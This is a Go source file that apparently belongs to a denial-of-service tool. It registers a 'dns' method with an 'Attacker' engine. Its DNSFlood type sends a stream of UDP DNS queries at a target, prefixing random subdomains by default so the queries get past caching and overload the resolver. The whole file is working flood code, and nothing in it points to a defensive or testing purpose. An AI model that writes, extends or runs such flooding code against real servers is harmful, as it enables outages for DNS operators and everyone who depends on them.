package methods

import (
	"sync"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("dns", false, func() engine.Attacker { return &DNSFlood{} })
}

// DNSFlood sends DNS queries over UDP.
type DNSFlood struct {
	pool      *udpPool
	domain    string
	qtype     uint16
	randomSub bool
	once      sync.Once
}

func (d *DNSFlood) Setup(cfg *engine.Config) error {
	d.domain = cfg.StringOpt("domain", cfg.Target)
	d.qtype = uint16(clampInt(cfg.IntOpt("qtype", 1), 1, 65535))
	d.randomSub = cfg.BoolOpt("random_subdomain", true)
	addr, err := resolveUDP(cfg.Target, cfg.Port)
	if err != nil {
		return err
	}
	d.pool = newUDPPool(addr)
	return nil
}

func (d *DNSFlood) Strike(wid int) (int, error) {
	name := d.domain
	if d.randomSub {
		name = netutil.RandString(8) + "." + d.domain
	}
	pkt := netutil.BuildDNSQuery(name, d.qtype)
	return d.pool.send(wid, pkt)
}

func (d *DNSFlood) Close() {
	d.once.Do(func() {
		if d.pool != nil {
			d.pool.close()
		}
	})
}
